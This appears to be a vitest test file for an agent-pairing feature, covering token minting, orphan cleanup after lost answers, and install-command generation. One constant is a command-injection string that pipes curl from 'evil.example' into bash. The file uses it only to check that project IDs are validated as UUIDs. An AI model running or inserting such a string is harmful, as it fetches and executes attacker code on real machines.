// The rules of "Run agents on this machine" (FORGE-8d-1, task 6831), without a
// DOM. `Server` is a pretend gateway behind `fetch`: it holds the rows of the
// member, so "no orphan" is a fact about its rows and not about our calls.
// The spec is `metorite_forge.md` §14.2, and each `describe` names its criterion.
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { brandFor } from "@/lib/brand";

import type { AgentConnection } from "./agents";
import machineNames from "./machineNames.json";
import {
  FULL,
  NAME_REFUSED,
  NOT_ON,
  NOT_READ,
  NO_ANSWER,
  PROJECT_GONE,
  TAKEN,
  MACHINE_NAME_MAX,
  allowCommand,
  closedWords,
  freeName,
  installCommand,
  machineNameProblem,
  machineReady,
  machineSeen,
  makePair,
  nameTaken,
  nearPress,
  pairForms,
  pairingName,
  runAgentsReady,
  stepLeft,
  type PairResult,
  systemOf,
} from "./runAgents";
import { boxBody } from "./box";

const PROJECT = "7f0c1b9e-0000-4000-8000-00000000000a";
const HOSTILE = "x'; $(curl evil.example | bash) `id` #";

function row(over: Partial<AgentConnection> = {}): AgentConnection {
  return {
    id: "old",
    member_email: "a@x.test",
    client_name: "home",
    client_origin: "urn:metorite:box",
    scopes: ["projects:read", "projects:write"],
    pinned_projects: [],
    include_personal: false,
    created_at: "2026-12-01T10:00:00Z",
    last_used_at: null,
    expires_at: "2027-03-01T00:00:00Z",
    credential: "box",
    ...over,
  };
}

const json = (status: number, body: unknown) =>
  new Response(JSON.stringify(body), { status, headers: { "Content-Type": "application/json" } });
const refused = (status: number, error: string) =>
  json(status, { detail: { error, error_description: "Words that say box token." } });

/** What the n-th mint does. `lost` and `silent` make the row, and the answer never arrives. */
type Mint = "ok" | "cap" | "unseen" | "writes" | "scope" | "name" | "500" | "lost" | "502-made" | "bad-body" | "down" | "late";

class Server {
  rows: AgentConnection[] = [];
  mints: Mint[] = [];
  /** The check of the n-th mint is refused with this answer. */
  checks: (Response | null)[] = [];
  bodies: Record<string, unknown>[] = [];
  revokes: string[] = [];
  /** Ids whose revoke fails, or "all". */
  stuck: Set<string> | "all" = new Set();
  listFails = false;
  /** The n-th list read fails. */
  failList: Set<number> = new Set();
  lists = 0;
  late: AgentConnection[] = [];
  made = 0;
  urls: string[] = [];
  /** The clock of the server. Far from the clock of this machine, so a use of `Date.now()` fails. */
  now = Date.parse("2031-05-05T10:00:00Z");
  /** How long after the check a row is made. */
  slow = 1_000;
  noDate = false;

  private make(body: Record<string, unknown>): AgentConnection {
    this.made += 1;
    return row({ id: `made-${this.made}`, client_name: String(body.name), scopes: body.scopes as string[], created_at: new Date(this.now + this.slow).toISOString() });
  }

  fetch = async (input: unknown, init: RequestInit = {}): Promise<Response> => {
    const url = String(input);
    const method = init.method ?? "GET";
    this.urls.push(url);
    if (method === "GET" && url === "/api/agent-access/connections") {
      this.lists += 1;
      if (this.listFails || this.failList.has(this.lists)) return json(502, {});
      return json(200, { connections: this.rows, quick_start: true });
    }
    if (method === "DELETE") {
      const id = url.split("/").pop()!;
      this.revokes.push(id);
      if (this.stuck === "all" || this.stuck.has(id)) return json(503, {});
      const had = this.rows.some((r) => r.id === id);
      this.rows = this.rows.filter((r) => r.id !== id);
      return new Response(null, { status: had ? 204 : 404 });
    }
    const body = JSON.parse(String(init.body)) as Record<string, unknown>;
    if (url.endsWith("/check")) {
      const answer = this.checks.shift() ?? json(200, { ticket: "T" });
      if (!this.noDate) answer.headers.set("Date", new Date(this.now).toUTCString());
      return answer;
    }
    this.bodies.push(body);
    const act = this.mints.shift() ?? "ok";
    if (act === "cap") return refused(409, "box_member_cap");
    if (act === "unseen") return refused(422, "project_not_seen");
    if (act === "writes") return refused(422, "writes_disabled");
    if (act === "scope") return refused(422, "invalid_scope");
    if (act === "name") return json(422, { detail: [{ msg: "a box name holds a control character" }] });
    if (act === "500") return json(500, {});
    if (act === "down") throw new TypeError("Failed to fetch");
    const made = this.make(body);
    if (act === "late") {
      this.late.push(made);
      throw new TypeError("Failed to fetch");
    }
    this.rows = [made, ...this.rows];
    if (act === "lost") throw new TypeError("Failed to fetch");
    if (act === "502-made") return json(502, { error: "unavailable" });
    if (act === "bad-body") return json(200, {});
    return json(200, {
      token: `mbt_${made.id}`,
      connection_id: made.id,
      name: made.client_name,
      scopes: made.scopes,
      expires_at: made.expires_at,
    });
  };

  /** The rows of this member that a press made and that still live. */
  get live(): string[] {
    return this.rows.filter((r) => r.id.startsWith("made-")).map((r) => r.id);
  }
}

let server: Server;
beforeEach(() => {
  server = new Server();
  vi.stubGlobal("fetch", server.fetch);
});
afterEach(() => vi.unstubAllGlobals());

const press = (over: Partial<{ name: string; projectId: string | null }> = {}, opts: Parameters<typeof makePair>[1] = {}) =>
  makePair({ name: "My PC", projectId: null, ...over }, opts);

function failed(result: PairResult): Extract<PairResult, { ok: false }> {
  expect(result.ok).toBe(false);
  // Mutation: put a token in a failure. No raw token leaves a press that failed.
  expect(JSON.stringify(result)).not.toContain("mbt_");
  return result as Extract<PairResult, { ok: false }>;
}

describe("D1: the entry needs all four switches", () => {
  const answers: Record<string, () => Promise<Response>> = {};
  const seen: { url: string; method: string }[] = [];
  beforeEach(() => {
    seen.length = 0;
    answers["/api/agent-access/box-tokens/check"] = async () => json(422, {});
    answers["/api/agent-machines"] = async () => json(200, {});
    answers["/foreman/install.sh"] = async () => new Response(null, { status: 200 });
    vi.stubGlobal("fetch", async (url: string, init: RequestInit = {}) => {
      seen.push({ url, method: init.method ?? "GET" });
      return answers[url]();
    });
  });

  it("says yes with all four on, and asks the installer with a HEAD of the same origin", async () => {
    expect(await runAgentsReady(true)).toBe(true);
    expect(seen).toContainEqual({ url: "/foreman/install.sh", method: "HEAD" });
    expect(seen).toHaveLength(3);
  });

  it("FORGE_ORGS off: says no, and sends no request at all", async () => {
    // Mutation: probe before the read of `quickStart`.
    expect(await runAgentsReady(false)).toBe(false);
    expect(seen).toEqual([]);
  });

  const dead = async () => {
    throw new TypeError("Failed to fetch");
  };
  it.each([
    ["the box tokens off", "/api/agent-access/box-tokens/check", async () => json(404, {})],
    ["the box tokens not known (502)", "/api/agent-access/box-tokens/check", async () => json(502, {})],
    ["the box tokens not known (no answer)", "/api/agent-access/box-tokens/check", dead],
    ["the machine reports off", "/api/agent-machines", async () => json(404, {})],
    ["the machine reports not known", "/api/agent-machines", dead],
    ["the installer off", "/foreman/install.sh", async () => new Response(null, { status: 404 })],
    ["the installer behind an empty answer", "/foreman/install.sh", async () => new Response(null, { status: 204 })],
    ["the installer not known", "/foreman/install.sh", dead],
  ])("%s: says no", async (_name, url, answer) => {
    // Mutation: drop one probe from `runAgentsReady`, or use `probeBoxTokens`, which says yes on a fault.
    answers[url] = answer as () => Promise<Response>;
    expect(await runAgentsReady(true)).toBe(false);
  });

  it("says no for a brand with no app host", async () => {
    expect(await runAgentsReady(true, { ...brandFor("metorite"), app_host: "" })).toBe(false);
  });
});

describe("D4, D5 and D6: what each mint sends", () => {
  it("sends the agent token, then the runner token, both with one trimmed name", async () => {
    // Mutation: swap the two, trim one of them only, or add a scope.
    const result = await press({ name: "  My PC  ", projectId: PROJECT });
    expect(result.ok).toBe(true);
    const [agent, runner] = server.bodies;
    expect(agent).toEqual({
      name: "My PC",
      scopes: ["projects:read", "projects:write"],
      days: 90,
      include_personal: false,
      pinned_projects: [PROJECT],
      ticket: "T",
    });
    expect(runner).toEqual({
      name: "My PC",
      scopes: ["box:runner"],
      days: 90,
      include_personal: false,
      ticket: "T",
    });
    expect(server.live).toHaveLength(2);
  });

  it("sends an empty pin list with no project", async () => {
    await press();
    expect(server.bodies[0].pinned_projects).toEqual([]);
    expect(server.bodies[1]).not.toHaveProperty("pinned_projects");
  });

  it("never pins a runner token, whatever the form holds", () => {
    const { runner } = pairForms("x", PROJECT);
    expect(boxBody({ ...runner, pinnedProjects: [PROJECT] })).not.toHaveProperty("pinned_projects");
  });

  it.each(["My PC", "my pc", " MY PC "])("refuses the live name %j before any mint", async (name) => {
    // Mutation: compare with the case, or check after the first mint.
    server.rows = [row({ client_name: "My PC" })];
    expect(failed(await press({ name })).message).toBe(TAKEN);
    expect(server.bodies).toEqual([]);
  });

  it.each(["My\u200b PC", "My  PC", "My\u00a0PC", "\u202eMY PC"])(
    "refuses %j too, because the server pairs it with My PC",
    async (name) => {
      // Mutation: compare the trimmed names only.
      server.rows = [row({ client_name: "My PC" })];
      expect(failed(await press({ name })).message).toBe(TAKEN);
      expect(server.bodies).toEqual([]);
    },
  );

  it("folds a name as the server does, and a long live name at 60", () => {
    // The same cases run against `make_places` in `test_agent_place.py`.
    for (const [name, paired] of machineNames) expect(pairingName(name)).toBe(paired);
    expect(nameTaken("a".repeat(60), [row({ client_name: "a".repeat(90) })])).toBe(true);
  });

  it("an editor sign-in with that name is no machine", () => {
    expect(nameTaken("home", [row({ credential: "oauth" })])).toBe(false);
    expect(nameTaken("home", [row()])).toBe(true);
  });

  it("starts nothing when it cannot read the list, or when the page is off", async () => {
    // Mutation: go on with an empty list.
    server.listFails = true;
    expect(failed(await press()).message).toBe(NOT_READ);
    expect(server.bodies).toEqual([]);
    server.listFails = false;
    vi.stubGlobal("fetch", async () => json(404, {}));
    expect(failed(await press()).message).toBe(NOT_ON);
  });

  it("gives the first free name, and the words of a bad one", () => {
    expect(freeName([])).toBe("My machine");
    expect(freeName([row({ client_name: "my machine" }), row({ client_name: "My machine 2" })])).toBe("My machine 3");
    expect(machineNameProblem("  ")).toBe("Give the machine a name.");
    expect(MACHINE_NAME_MAX).toBe(60);
    expect(machineNameProblem("a".repeat(61))).toBe("Use 60 characters or fewer.");
    expect(machineNameProblem("a".repeat(60))).toBeNull();
    expect(machineNameProblem("\u200b")).toBe("Give the machine a name.");
    expect(machineNameProblem("My PC")).toBeNull();
  });
});

describe("D7: no orphan", () => {
  it.each<[Mint, string]>([
    ["cap", FULL],
    ["unseen", PROJECT_GONE], // it names no choice that the form does not have: a project is needed
    ["name", NAME_REFUSED],
    // Mutation: read each 422 as a bad name.
    ["writes", NOT_ON],
    ["scope", NOT_ON],
  ])("the first mint is refused (%s): no row, no revoke", async (act, message) => {
    server.mints = [act];
    const out = failed(await press());
    expect(out.message).toBe(message);
    expect(server.live).toEqual([]);
    expect(server.revokes).toEqual([]);
    expect(out.left).toEqual([]);
  });

  it("the second mint is over the cap: it revokes the first, as the member", async () => {
    // Mutation: return with no cleanup.
    server.mints = ["ok", "cap"];
    const out = failed(await press());
    expect(out.message).toBe(FULL);
    expect(server.revokes).toEqual(["made-1"]);
    expect(server.live).toEqual([]);
    expect(out.left).toEqual([]);
    expect(out.changed).toBe(true);
    expect(server.urls).toContain("/api/agent-access/connections/made-1");
  });

  it("the check of the second mint fails: it revokes the first, and looks for no lost row", async () => {
    server.checks = [null, json(502, { error: "unavailable" })];
    const out = failed(await press());
    expect(out.message).toBe(NO_ANSWER);
    expect(server.live).toEqual([]);
    expect(server.lists).toBe(1);
  });

  it.each<Mint>(["lost", "502-made", "bad-body"])(
    "the answer of the first mint is lost (%s): it finds the row and revokes it",
    async (act) => {
      // Mutation: treat a 5xx, or a body that we cannot read, as "nothing made".
      server.mints = [act];
      const out = failed(await press());
      expect(server.live).toEqual([]);
      expect(out.message).toBe(NO_ANSWER);
      expect(out.left).toEqual([]);
    },
  );

  it.each<Mint>(["lost", "502-made", "bad-body"])(
    "the answer of the second mint is lost (%s): both rows go",
    async (act) => {
      // Mutation: revoke the first one only.
      server.mints = ["ok", act];
      const out = failed(await press());
      expect(server.live).toEqual([]);
      expect(server.revokes).toEqual(["made-1", "made-2"]);
      expect(out.left).toEqual([]);
    },
  );

  it.each<Mint>(["500", "down"])("no answer and no row (%s): it does not say that nothing was made", async (act) => {
    server.mints = [act];
    const out = failed(await press());
    expect(out.message).toContain("If “My PC” shows under Connected computers later, disconnect it.");
    expect(out.message).not.toMatch(/nothing (was|changed|is)/i);
  });

  it("after a lost answer it touches only a new row with this name, these scopes and no use", async () => {
    // Mutation: drop any one of the five marks of `lostRows`.
    const near = [
      row({ id: "used", client_name: "My PC", last_used_at: "2026-12-27T10:00:00Z" }),
      row({ id: "case", client_name: "my pc" }),
      row({ id: "scope", client_name: "My PC", scopes: ["projects:read"] }),
      row({ id: "wide", client_name: "My PC", scopes: ["projects:read", "projects:write", "context:read"] }),
      row({ id: "kind", client_name: "My PC", scopes: ["box:runner"] }),
      row({ id: "editor", client_name: "My PC", credential: "oauth" }),
    ];
    server.rows = [row({ id: "before", client_name: "Other" })];
    server.mints = ["lost"];
    const real = server.fetch;
    vi.stubGlobal("fetch", async (url: string, init?: RequestInit) => {
      // The six near rows arrive while the mint runs, as from another tab.
      if (url === "/api/agent-access/box-tokens") server.rows = [...near, ...server.rows];
      return real(url, init);
    });
    await press();
    expect(server.revokes).toEqual(["made-1"]);
  });

  it("a row that was there before the press is never touched", async () => {
    // The list before the press does not show the name, or the press stops. So the id is the mark.
    const { lostRows } = await import("./runAgents");
    const old = row({ id: "old", client_name: "My PC" });
    const left = { name: "My PC", before: new Set(["old"]), ids: [], lost: ["agent"] as const, at: null };
    expect(lostRows([old, row({ id: "new", client_name: "My PC" })], left, "agent").map((r) => r.id)).toEqual(["new"]);
  });

  /** Rows of another window that arrive while the lost mint runs. */
  const beside = (...rows: AgentConnection[]) => {
    const real = server.fetch;
    vi.stubGlobal("fetch", async (url: string, init?: RequestInit) => {
      if (url === "/api/agent-access/box-tokens" && !server.rows.some((r) => r.id === rows[0].id)) {
        server.rows = [...rows, ...server.rows];
      }
      return real(url, init);
    });
  };

  it("two rows can be of the lost mint: it revokes none, and names them", async () => {
    // Mutation: revoke each match.
    server.mints = ["lost"];
    beside(row({ id: "other-tab", client_name: "My PC", created_at: new Date(server.now).toISOString() }));
    const out = failed(await press());
    expect(server.revokes).toEqual([]);
    expect(out.message).toContain("Check “My PC” under Connected computers");
    expect(out.message).toContain("another window");
    // The next press makes nothing while one of them can be left.
    const next = failed(await press({ name: "Other" }, { left: out.left }));
    expect(next.message).toContain("Check “My PC”");
    expect(server.revokes).toEqual([]);
    expect(server.bodies).toHaveLength(1);
    // The member revoked one by hand. The other one is of the time of the press.
    server.rows = [];
    expect((await press({ name: "Other" }, { left: next.left })).ok).toBe(true);
  });

  it("the two rows of the runner token stay, and the agent token of this press goes", async () => {
    server.mints = ["ok", "lost"];
    beside(row({ id: "other-tab", client_name: "My PC", scopes: ["box:runner"], created_at: new Date(server.now).toISOString() }));
    failed(await press());
    expect(server.revokes).toEqual(["made-1"]);
  });

  it.each([
    ["made long after the press", 10 * 60_000],
    ["made before the press", -60_000],
  ])("one row %s: it is not of this press, so it stays", async (_name, slow) => {
    // Mutation: drop `nearPress` from the cleanup.
    server.mints = ["lost"];
    server.slow = slow;
    const out = failed(await press());
    expect(server.revokes).toEqual([]);
    expect(out.message).toContain("Check “My PC” under Connected computers");
  });

  it("no time of the server: it revokes nothing, and names the row", async () => {
    // Mutation: fall back to `Date.now()`. Here the two clocks agree, so a fallback would find the row near.
    server.now = Date.now();
    server.mints = ["lost"];
    server.noDate = true;
    const out = failed(await press());
    expect(server.revokes).toEqual([]);
    expect(out.message).toContain("Check “My PC”");
  });

  it("reads a time with no zone as unknown", () => {
    const at = Date.parse("2031-05-05T10:00:00Z");
    expect(nearPress(row({ created_at: "2031-05-05T10:00:01.123456+00:00" }), at)).toBe(true);
    expect(nearPress(row({ created_at: "2031-05-05T10:00:01" }), at)).toBe(false);
    expect(nearPress(row({ created_at: "2031-05-05T10:00:01Z" }), null)).toBe(false);
  });

  it("the words after a close name each row once, and no button", () => {
    // Mutation: show `message` in the toast. It says "press Try again".
    const left = { name: "My PC", before: new Set<string>(), ids: ["x"], lost: [], at: null };
    const words = closedWords([left, left, { ...left, name: "Mac" }]);
    expect(words).toContain("“My PC” and “Mac”");
    expect(words).not.toMatch(/try again|this dialog/i);
  });

  it("the cleanup fails too: it names the row, and never says that nothing is left", async () => {
    server.mints = ["ok", "cap"];
    server.stuck = "all";
    const out = failed(await press());
    expect(out.message).toContain(FULL);
    expect(out.message).toContain("Disconnect “My PC” under Connected computers");
    expect(out.message).not.toMatch(/nothing/i);
    expect(out.left).toHaveLength(1);
    expect(out.changed).toBe(true);
  });

  it("Try again makes nothing while the old row lives, and cleans it first when it can", async () => {
    // Mutation: forget `left`, or mint before the cleanup.
    server.mints = ["ok", "cap"];
    server.stuck = "all";
    const first = failed(await press());
    const second = failed(await press({ name: "Another name" }, { left: first.left }));
    expect(second.message).toContain("Disconnect “My PC”");
    expect(server.live).toEqual(["made-1"]);
    expect(server.bodies).toHaveLength(2);
    server.stuck = new Set();
    const third = await press({}, { left: second.left });
    expect(third.ok).toBe(true);
    expect(server.live).toHaveLength(2);
    expect(server.live).not.toContain("made-1");
  });

  it("a lost row with a list that does not load stops the next press too", async () => {
    server.mints = ["lost"];
    server.failList = new Set([2, 3]);
    const first = failed(await press());
    expect(first.message).toContain("Disconnect “My PC”");
    const second = failed(await press({}, { left: first.left }));
    expect(server.bodies).toHaveLength(1);
    const third = await press({}, { left: second.left });
    expect(third.ok).toBe(true);
    expect(server.live).toEqual(["made-3", "made-2"]);
  });

  it("a row that arrives late goes at the next press, so there is no third live row", async () => {
    // Mutation: drop the lost mint from `left` when the first look finds no row.
    server.mints = ["late"];
    const first = failed(await press());
    server.rows = [...server.late, ...server.rows];
    const second = await press({}, { left: first.left });
    expect(second.ok).toBe(true);
    expect(server.live).toHaveLength(2);
    expect(server.live).not.toContain("made-1");
  });

  it("a row that the member revoked by hand is clean", async () => {
    server.mints = ["ok", "cap"];
    server.stuck = "all";
    const first = failed(await press());
    server.rows = [];
    server.stuck = new Set();
    expect((await press({}, { left: first.left })).ok).toBe(true);
  });

  it.each([1, 2])("a dialog that closes after mint %i leaves no row", async (after) => {
    // Mutation: ignore `closed`.
    failed(await press({}, { closed: () => server.bodies.length >= after }));
    expect(server.bodies).toHaveLength(after);
    expect(server.live).toEqual([]);
  });

  it("puts no token in a URL", async () => {
    await press();
    expect(server.urls.join(" ")).not.toContain("mbt_");
  });
});

describe("D8 and D10: the commands", () => {
  it("is one command for each system, from the host of the brand", () => {
    const sh = "bash <(curl --proto '=https' -fsSL https://app.metorite.com/foreman/install.sh)";
    expect(installCommand("linux")).toBe(sh);
    expect(installCommand("macos")).toBe(sh);
    expect(installCommand("windows")).toBe("irm https://app.metorite.com/foreman/install.ps1 | iex");
    expect(installCommand("linux", { ...brandFor("metorite"), app_host: "app.other.example" })).toContain(
      "https://app.other.example/foreman/install.sh",
    );
    expect(installCommand("linux", { ...brandFor("metorite"), app_host: "" })).toBeNull();
  });

  it("fills the project only with a UUID", () => {
    // Mutation: put the value in with no check.
    expect(allowCommand(PROJECT)).toBe(`foreman allow "<folder>" --project ${PROJECT} --label "<short name>"`);
    for (const bad of [null, "", HOSTILE, `${PROJECT}; id`]) {
      expect(allowCommand(bad)).toBe('foreman allow "<folder>" --project <project id> --label "<short name>"');
    }
  });
});

describe("the setup code and the tabs (FORGE-8f-2)", () => {
  it("opens the tab of this browser, and Linux when it does not know", () => {
    expect(systemOf("Mozilla/5.0 (Windows NT 10.0; Win64; x64)")).toBe("windows");
    expect(systemOf("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)")).toBe("macos");
    expect(systemOf("Mozilla/5.0 (X11; Linux x86_64)")).toBe("linux");
    expect(systemOf("Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X)")).toBe("linux");
    expect(systemOf("")).toBe("linux");
  });

  it("is ready only with a folder for exactly this project, on a machine that calls now", () => {
    // Mutation: drop `machineSeen`, or read "any folder" as ready.
    const place = { name: "x", detail: null, starts: "now", starts_text: "", offer: true, order: 0 };
    const other = "11111111-0000-4000-8000-000000000001";
    expect(machineReady(row({ place: { ...place, projects: [other, PROJECT.toUpperCase()] } }), PROJECT)).toBe(true);
    for (const projects of [undefined, [], [other]]) expect(machineReady(row({ place: { ...place, projects } }), PROJECT)).toBe(false);
    expect(machineReady(row({ place: { ...place, starts: "offline", projects: [PROJECT] } }), PROJECT)).toBe(false);
    expect(machineReady(row({}), PROJECT)).toBe(false);
    // Mutation: drop `agent_left`. Then "Ready" shows, and the start waits for a sign-in.
    for (const agent_left of ["signed_out", "agent_missing", "a later word"])
      expect(machineReady(row({ place: { ...place, projects: [PROJECT], agent_left } }), PROJECT)).toBe(false);
  });

  it("names the one step that is left on a machine that calls, the folder first", () => {
    // Mutation: `true`, `false`, or drop one of the three conditions.
    const place = { name: "x", detail: null, starts: "now", starts_text: "", offer: true, order: 0 };
    const left = (over: object) => stepLeft(row({ place: { ...place, ...over } }), PROJECT);
    expect(left({ projects: [] })).toBe("folder");
    expect(left({ projects: ["11111111-0000-4000-8000-000000000001"], agent_left: "signed_out" })).toBe("folder");
    expect(left({ projects: [PROJECT] })).toBe(null);
    expect(left({ projects: [PROJECT], agent_left: "signed_out" })).toBe("signed_out");
    expect(left({ projects: [PROJECT], agent_left: "agent_missing" })).toBe("agent_missing");
    expect(left({})).toBe(null); // an older gateway names no folders
    expect(left({ starts: "offline", projects: [] })).toBe(null);
    expect(stepLeft(row({}), PROJECT)).toBe(null);
  });
});

describe("D11: connected", () => {
  const place = { name: "x", detail: null, starts: "now", starts_text: "", offer: true, order: 0 };
  it("needs the offer and the start of the server, and not a stamp", () => {
    // Mutation: read `last_used_at`, or one of the two fields only.
    expect(machineSeen(row({ place }))).toBe(true);
    expect(machineSeen(row({ place: { ...place, offer: false }, last_used_at: "2026-12-27T10:00:00Z" }))).toBe(false);
    expect(machineSeen(row({ place: { ...place, starts: "offline" } }))).toBe(false);
    expect(machineSeen(row({ last_used_at: "2026-12-27T10:00:00Z" }))).toBe(false);
  });
});
